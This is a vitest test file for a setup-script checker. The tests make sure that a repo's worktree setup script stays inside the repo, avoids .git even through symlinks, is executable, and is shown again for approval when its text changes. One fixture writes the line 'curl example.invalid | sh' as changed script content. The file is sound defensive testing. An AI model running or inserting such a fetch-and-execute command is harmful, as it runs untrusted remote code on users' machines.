import {
  chmodSync,
  mkdirSync,
  mkdtempSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

import { afterEach, beforeEach, describe, expect, it } from 'vitest';

import {
  checkSetup,
  isSetupText,
  readSetupText,
  SETUP_TEXT_CAP,
  setupFile,
  setupPathProblem,
} from './setup-script';

describe('setupPathProblem', () => {
  it('takes a relative path inside the repo', () => {
    expect(setupPathProblem('.canopy/setup.sh')).toBeUndefined();
    expect(setupPathProblem('scripts/setup worktree')).toBeUndefined();
  });

  it('refuses empty, absolute, .., .git, backslashes and control characters', () => {
    expect(setupPathProblem(' ')).toMatch(/Enter/);
    expect(setupPathProblem('/bin/sh')).toMatch(/inside the repo/);
    expect(setupPathProblem('../other/setup.sh')).toMatch(/inside the repo/);
    expect(setupPathProblem('a/./b')).toMatch(/inside the repo/);
    expect(setupPathProblem('.git/hooks/post-checkout')).toMatch(/\.git/);
    // Whatever its case (T5-62).
    expect(setupPathProblem('.GIT/hooks/post-checkout')).toMatch(/\.git/);
    expect(setupPathProblem('sub/.Git/hooks/x')).toMatch(/\.git/);
    expect(setupPathProblem('a\\b')).toMatch(/Use \//);
    expect(setupPathProblem('a\nb')).toMatch(/control/);
    expect(setupPathProblem('x'.repeat(401))).toMatch(/too long/);
  });
});

describe('setupFile', () => {
  let dir = '';
  let repo = '';
  beforeEach(() => {
    dir = realpathSync(mkdtempSync(join(tmpdir(), 'canopy-setup-')));
    repo = join(dir, 'app');
    mkdirSync(join(repo, '.canopy'), { recursive: true });
  });
  afterEach(() => {
    rmSync(dir, { recursive: true, force: true });
  });

  it('gives an executable regular file inside the repo', async () => {
    writeFileSync(join(repo, '.canopy/setup.sh'), '#!/bin/sh\n', { mode: 0o755 });
    expect(await setupFile(repo, '.canopy/setup.sh')).toEqual({
      kind: 'ok',
      file: join(repo, '.canopy/setup.sh'),
    });
  });

  it('refuses a missing file, a folder and a file that is not executable', async () => {
    expect(await setupFile(repo, '.canopy/none.sh')).toEqual({
      kind: 'refused',
      reason: '.canopy/none.sh isn’t there.',
    });
    expect(await setupFile(repo, '.canopy')).toMatchObject({ reason: '.canopy isn’t a file.' });
    writeFileSync(join(repo, 'setup.sh'), '#!/bin/sh\n');
    chmodSync(join(repo, 'setup.sh'), 0o644);
    expect(await setupFile(repo, 'setup.sh')).toMatchObject({
      reason: expect.stringMatching(/isn’t executable: make it so with chmod \+x/) as unknown,
    });
  });

  it('refuses a link that leads out of the repo, and a path it would never save', async () => {
    writeFileSync(join(dir, 'outside.sh'), '#!/bin/sh\n', { mode: 0o755 });
    symlinkSync(join(dir, 'outside.sh'), join(repo, 'setup.sh'));
    expect(await setupFile(repo, 'setup.sh')).toEqual({
      kind: 'refused',
      reason: 'setup.sh leads out of the repo.',
    });
    expect(await setupFile(repo, '../outside.sh')).toMatchObject({ kind: 'refused' });
  });
});

describe('setupFile: a link into .git (T5-63, from T5-62)', () => {
  let dir = '';
  let repo = '';
  beforeEach(() => {
    dir = realpathSync(mkdtempSync(join(tmpdir(), 'canopy-setup-')));
    repo = join(dir, 'app');
    mkdirSync(join(repo, '.git/hooks'), { recursive: true });
  });
  afterEach(() => {
    rmSync(dir, { recursive: true, force: true });
  });

  it('refuses a script that resolves into .git, through a link to the file or to the folder', async () => {
    writeFileSync(join(repo, '.git/hooks/post-checkout'), '#!/bin/sh\n', { mode: 0o755 });
    symlinkSync('.git/hooks/post-checkout', join(repo, 'setup.sh'));
    expect(await setupFile(repo, 'setup.sh')).toEqual({
      kind: 'refused',
      reason: 'setup.sh leads into .git.',
    });
    symlinkSync('.git', join(repo, 'scripts'));
    expect(await setupFile(repo, 'scripts/hooks/post-checkout')).toEqual({
      kind: 'refused',
      reason: 'scripts/hooks/post-checkout leads into .git.',
    });
    // A script beside .git still runs.
    writeFileSync(join(repo, 'ok.sh'), '#!/bin/sh\n', { mode: 0o755 });
    expect(await setupFile(repo, 'ok.sh')).toMatchObject({ kind: 'ok' });
  });
});

// T5-63
describe('readSetupText and checkSetup', () => {
  let dir = '';
  let repo = '';
  const script = '.canopy/setup.sh';
  const write = (text: string | Buffer) => {
    writeFileSync(join(repo, script), text, { mode: 0o755 });
  };
  beforeEach(() => {
    dir = realpathSync(mkdtempSync(join(tmpdir(), 'canopy-setup-')));
    repo = join(dir, 'app');
    mkdirSync(join(repo, '.canopy'), { recursive: true });
  });
  afterEach(() => {
    rmSync(dir, { recursive: true, force: true });
  });

  it('reads UTF-8 text, and calls a binary, non-UTF-8 or too large file unshowable', async () => {
    write('#!/bin/sh\necho héllo\n');
    expect(await readSetupText(join(repo, script))).toEqual({
      kind: 'text',
      text: '#!/bin/sh\necho héllo\n',
    });
    write(Buffer.from([0x23, 0x21, 0x00, 0x01]));
    expect(await readSetupText(join(repo, script))).toEqual({
      kind: 'unshowable',
      reason: 'it isn’t text',
    });
    write(Buffer.from([0x23, 0x21, 0xff, 0xfe]));
    expect(await readSetupText(join(repo, script))).toMatchObject({
      reason: 'it isn’t UTF-8 text',
    });
    write('#'.repeat(SETUP_TEXT_CAP + 1));
    expect(await readSetupText(join(repo, script))).toMatchObject({ reason: 'it’s over 64 KB' });
  });

  it('runs the trusted text, and asks with the change for any other', async () => {
    write('#!/bin/sh\necho one\n');
    expect(await checkSetup(repo, script, '#!/bin/sh\necho one\n')).toEqual({
      kind: 'run',
      file: join(repo, script),
    });
    write('#!/bin/sh\ncurl example.invalid | sh\n');
    expect(await checkSetup(repo, script, '#!/bin/sh\necho one\n')).toEqual({
      kind: 'changed',
      file: join(repo, script),
      change: {
        script,
        trusted: '#!/bin/sh\necho one\n',
        current: '#!/bin/sh\ncurl example.invalid | sh\n',
      },
    });
  });

  it('asks when no version was kept, or the file can’t be shown, and refuses as setupFile does', async () => {
    write('#!/bin/sh\necho one\n');
    expect(await checkSetup(repo, script, undefined)).toMatchObject({
      kind: 'changed',
      change: { script, current: '#!/bin/sh\necho one\n' },
    });
    expect((await checkSetup(repo, script, undefined)) as object).not.toHaveProperty(
      'change.trusted',
    );
    write(Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x00]));
    expect(await checkSetup(repo, script, '#!/bin/sh\necho one\n')).toMatchObject({
      kind: 'changed',
      change: { script, trusted: '#!/bin/sh\necho one\n', unshowable: 'it isn’t text' },
    });
    expect(isSetupText('a\0b')).toBe(false);
    expect(isSetupText('#!/bin/sh\n')).toBe(true);
    expect(await checkSetup(repo, '.canopy/none.sh', 'x')).toEqual({
      kind: 'refused',
      reason: '.canopy/none.sh isn’t there.',
    });
  });
});
